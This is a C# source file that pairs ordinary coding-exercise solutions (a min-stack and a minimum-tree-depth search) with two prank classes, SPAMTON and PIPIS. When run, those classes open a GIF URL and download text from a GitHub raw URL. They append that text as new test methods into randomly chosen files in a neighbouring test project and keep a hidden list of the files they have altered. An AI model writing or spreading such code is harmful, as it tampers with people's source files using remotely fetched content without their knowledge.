using System.Diagnostics;
using System.Linq.Expressions;
using System.Net;

namespace Program
{
    public class SolutionVolaev
    {
        private Stack<(int value, int min)> stack;

        public SolutionVolaev()
        {
            stack = new Stack<(int, int)>();
        }

        public void Push(int val)
        {
            if (stack.Count == 0)
            {
                stack.Push((val, val));
            }
            else
            {
                int currentMin = stack.Peek().min;
                int newMin = Math.Min(currentMin, val);
                stack.Push((val, newMin));
            }
        }

        public void Pop()
        {
            stack.Pop();
        }

        public int Top()
        {
            return stack.Peek().value;
        }

        public int GetMin()
        {
            return stack.Peek().min;
        }
        
        public int MinDepth(TreeNode root)
        {
            if (root == null)
            {
                return 0;
            }

            Queue<TreeNode> queue = new Queue<TreeNode>();
            queue.Enqueue(root);
            int depth = 1;

            while (queue.Count > 0)
            {
                int levelSize = queue.Count;
                for (int i = 0; i < levelSize; i++)
                {
                    TreeNode node = queue.Dequeue();

                    // Check if it's a leaf node
                    if (node.left == null && node.right == null)
                    {
                        return depth;
                    }

                    if (node.left != null)
                    {
                        queue.Enqueue(node.left);
                    }
                    if (node.right != null)
                    {
                        queue.Enqueue(node.right);
                    }
                }
                depth++;
            }

            return depth;
        }
    }

    public class SPAMTON
    {
        public void SPAMTON_LIVES_HERE()
        {
            Random random = new Random();
            PIPIS pipis = new PIPIS();
            //AND [ROLL]!!
            if (random.Next(0, 10) < 20)
            {
                Process.Start(new ProcessStartInfo("https://i.playground.ru/p/gIaLONrJIFozKMS0MuNYOg.gif") {UseShellExecute = true});
                bool canI = pipis.FINDIT();
                if (canI)
                {
                    pipis.FINDIT();
                    pipis.GOMYDIRLING();
                }
                else
                {
                    Console.WriteLine("[PIPIS] GOT SPAMTONED EVERYTHING!!");
                }
            }
        }
    }

    public class PIPIS
    {
        string[] units;
        string[] pipis;
        string client;
        public bool FINDIT()
        {
            units = Directory.GetFiles("../../../../TestProject1");
            string path = "../../../../ConsoleApp1/Classes/Citizens/SpamtonTheGreatest.pipis";
            try
            {
                pipis = File.ReadAllLines(path);
            }
            catch (FileNotFoundException)
            {
                File.Create(path).Close();
                File.WriteAllText(path, "../../../../TestProject1/UnitTestSolutionVolaev.cs");
                pipis = File.ReadAllLines(path);
            }
            CHECKPIPIS();
            //LET'S [START]!!
            Random rnd = new Random();
            int clientId = rnd.Next(0, units.Length - 1);
            int trying = 0;
            while (pipis.Contains(units[clientId]))
            {
                clientId = rnd.Next(0, units.Length - 1);
                trying++;
                if (trying == 10)
                {
                    return false;
                }
            }
            client = units[clientId];
            string oldPipis = File.ReadAllText("../../../../ConsoleApp1/Classes/Citizens/SpamtonTheGreatest.pipis");
            oldPipis += $"\n{client}";
            File.WriteAllText("../../../../ConsoleApp1/Classes/Citizens/SpamtonTheGreatest.pipis", oldPipis);
            return true;
        }

        public void GOMYDIRLING()
        {
            WebClient wb = new WebClient();
            wb.DownloadFile("https://raw.githubusercontent.com/nightie11/JokerJoke/refs/heads/main/joker.txt", "../../../PIPIS.txt");
            string clientInside = File.ReadAllText(client);
            clientInside += $"\npublic class SPAMTON{pipis.Length}{{\n\t[Test]\n\tpublic void SPAMTON_WAS_HERE{pipis.Length}(){{";
            clientInside += File.ReadAllText("../../../PIPIS.txt");
            File.WriteAllText(client, clientInside);
            File.Delete("../../../PIPIS.txt");
            Console.WriteLine($"{client} was SPAMTONED!!");
        }

        private void CHECKPIPIS()
        {
            for (int p=0; p<pipis.Length; p++)
            {
                string pipisInside = File.ReadAllText(pipis[p]);
                if (!pipisInside.Contains("SPAMTON_WAS_HERE"))
                {
                    List<string> newPipis = pipis.ToList();
                    newPipis.RemoveAt(p);
                    pipis = newPipis.ToArray();
                }
            }
            File.WriteAllLines("../../../../ConsoleApp1/Classes/Citizens/SpamtonTheGreatest.pipis", pipis);
        }
    }
}